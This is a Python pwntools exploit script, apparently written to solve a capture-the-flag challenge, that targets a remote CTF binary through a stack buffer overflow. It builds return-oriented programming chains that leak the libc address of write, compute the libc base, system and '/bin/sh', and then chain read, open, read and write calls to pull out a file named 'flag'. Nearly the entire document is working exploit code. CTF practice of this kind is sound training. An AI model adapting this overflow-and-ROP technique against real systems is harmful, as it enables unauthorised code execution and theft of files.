from pwn import *
from pwncli import *

context(os="linux",log_level="debug",arch="amd64")
# p=process("./pwn")
p=remote("ctf.npusec.org.cn",10702)
elf=ELF("./pwn")
libc=ELF("./libc.so.6")

def debug(p,_gdbscript=""):
    gdb.attach(p,gdbscript=_gdbscript)
    pause()

main_addr=elf.sym["main"]
"""Gadgets information
============================================================
0x00000000004011fd : pop rbp ; ret
0x00000000004013ac : pop rdi ; ret
0x00000000004013b0 : pop rdx ; ret
0x00000000004013ae : pop rsi ; ret
0x000000000040101a : ret
0x000000000040136f : ret 0x2be
0x00000000004013f9 : ret 0x8b48
0x000000000040128f : ret 0xc600
0x000000000040105a : ret 0xffff

Unique gadgets found: 9"""
ret_addr=0x40101a
pop_rdi_ret_addr=0x4013ac
pop_rsi_ret_addr=0x4013ae
pop_rdx_ret_addr=0x4013b0
write_got=elf.got["write"]
write_plt=elf.plt["write"]

nop=b'a'*0x38
payload_1=nop+p64(pop_rdi_ret_addr)+p64(1)+p64(pop_rsi_ret_addr)+\
    p64(write_got)+p64(pop_rdx_ret_addr)+p64(0x8)+p64(write_plt)+p64(main_addr)
#debug(p)
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_1)

p.recv(53)
write_addr=u64(p.recv(0x8))
#p.clean()
#print(f"\033[1;35m{hex(write_addr)}\033[0m")

libc_base=write_addr-libc.sym["write"]
system_addr=libc_base+libc.sym["system"]
bin_sh_addr=libc_base+next(libc.search(b"/bin/sh"))
execve_addr=libc_base+libc.sym["execve"]
open_addr=libc_base+libc.sym["open"]
read_addr=libc_base+libc.sym["read"]
write_addr=libc_base+libc.sym["write"]
bss_addr=elf.bss()+0x500#elf.bss()

# print(f"\033[1;35m{hex(execve_addr)},{hex(bin_sh_addr)}\033[0m")
print("read_addr",hex(read_addr))
#pause()

payload_2=nop+p64(pop_rdi_ret_addr)+p64(0)+p64(pop_rsi_ret_addr)+p64(bss_addr)\
    +p64(pop_rdx_ret_addr)+p64(0x8)+p64(read_addr)+p64(main_addr)
payload_3=nop+p64(pop_rdi_ret_addr)+p64(bss_addr)+p64(pop_rsi_ret_addr)+p64(0)\
    +p64(pop_rdx_ret_addr)+p64(0)+p64(open_addr)+p64(main_addr)
payload_4=nop+p64(pop_rdi_ret_addr)+p64(3)+p64(pop_rsi_ret_addr)+p64(bss_addr)\
    +p64(pop_rdx_ret_addr)+p64(0x100)+p64(read_addr)+p64(main_addr)
payload_5=nop+p64(pop_rdi_ret_addr)+p64(1)+p64(pop_rsi_ret_addr)+p64(bss_addr)\
    +p64(pop_rdx_ret_addr)+p64(0x100)+p64(write_addr)+p64(main_addr)

p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_2)
p.recv(53)
#pause()
p.send(b"flag\x00\x00\x00\x00")

#pause()
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_3)
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_4)
p.sendlineafter(b"I heard that you've already learned it, why not give it a try?\n",payload_5)
p.interactive()

